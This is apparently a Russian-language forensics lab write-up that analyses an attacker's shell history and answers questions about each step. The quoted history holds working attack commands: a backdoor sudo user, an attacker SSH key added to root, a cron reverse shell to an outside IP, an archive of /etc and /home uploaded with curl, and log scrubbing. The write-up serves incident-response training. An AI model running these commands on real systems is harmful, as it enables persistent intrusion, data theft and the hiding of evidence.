### Какого пользователя создал атакующий:

```
cat data3/shell_history.txt | grep "useradd"
```

```
sudo useradd -m -s /bin/bash support
```

### Куда этот пользователь был добавлен:

```
cat data3/shell_history.txt | grep "usermod"
```

```
sudo usermod -aG sudo support
```

### Чей ssh ключ был добавлен:

```
cat data3/shell_history.txt | grep "ssh"
```

```
mkdir -p ~/.ssh
echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIK7attackerkey attacker@kali' | sudo tee /root/.ssh/authorized_keys
```

### Что делает добавленная задача (вторая строка вывода команды):

Эта команда создает скрытый бэкдор (обратную оболочку / reverse shell) в планировщике задач Linux (cron), который каждые 5 минут подключается к удаленному серверу злоумышленника и дает ему доступ к терминалу.

```
cat data3/shell_history.txt | grep "crontab"
```

```
sudo crontab -l
 (crontab -l; echo '*/5 * * * * /bin/bash -c "bash -i >& /dev/tcp/203.0.113.50/4444 0>&1"') | crontab -
```

### Декодирование команды из base64:

```
grep "base64 -d" data3/shell_history.txt | awk '{print $2}' | base64 -d
```

```
tar czf /tmp/.cache.tar.gz /etc /home
```

### Почему некоторые команды начинаются с пробела:

Попытка скрыть команду от записи в историю — в Bash (при настройке `HISTCONTROL=ignorespace` или `ignoreboth`) команды, введённые с пробелом в начале, не сохраняются в `.bash_history`.

```
cat -n data3/shell_history.txt
```

```
     1	whoami
     2	id
     3	sudo -l
     4	cat /etc/passwd
     5	ls -la /home/
     6	 find / -perm -4000 2>/dev/null
     7	cat /etc/shadow
     8	sudo useradd -m -s /bin/bash support
     9	echo 'support:P@ssw0rd123' | sudo chpasswd
    10	sudo usermod -aG sudo support
    11	mkdir -p ~/.ssh
    12	echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIK7attackerkey attacker@kali' | sudo tee /root/.ssh/authorized_keys
    13	sudo crontab -l
    14	 (crontab -l; echo '*/5 * * * * /bin/bash -c "bash -i >& /dev/tcp/203.0.113.50/4444 0>&1"') | crontab -
    15	echo dGFyIGN6ZiAvdG1wLy5jYWNoZS50YXIuZ3ogL2V0YyAvaG9tZQ== | base64 -d
    16	tar czf /tmp/.cache.tar.gz /etc /home
    17	curl -T /tmp/.cache.tar.gz http://203.0.113.50:8080/collect
    18	rm -f /tmp/.cache.tar.gz
    19	 sed -i '/203.0.113.50/d' /var/log/auth.log
    20	history -c
```

### Что делает команда "sed -i '/203.0.113.50/d' ..."

Удаляет упоминаия адреса из лога.

### Удалось бы это по-настоящему на сервере с правами deploy?

Нет, поскольку `deploy` как правило не имеет прав на запись в этот файл.

### А если бы он стал root?

Если у deploy был беспарольный sudo (или пароль от него), то для успешной очистки лога ему пришлось бы написать sudo sed -i ... (или переключиться в root через sudo su). Без sudo терминал просто выдал бы ошибку sed: couldn't open temporary file /var/log/sedXXXXXX: Permission denied. 

### Финальная команда history -c — почему она не спасла атакующего?

Посколько она очистила историю терминала только в текущей сессии.

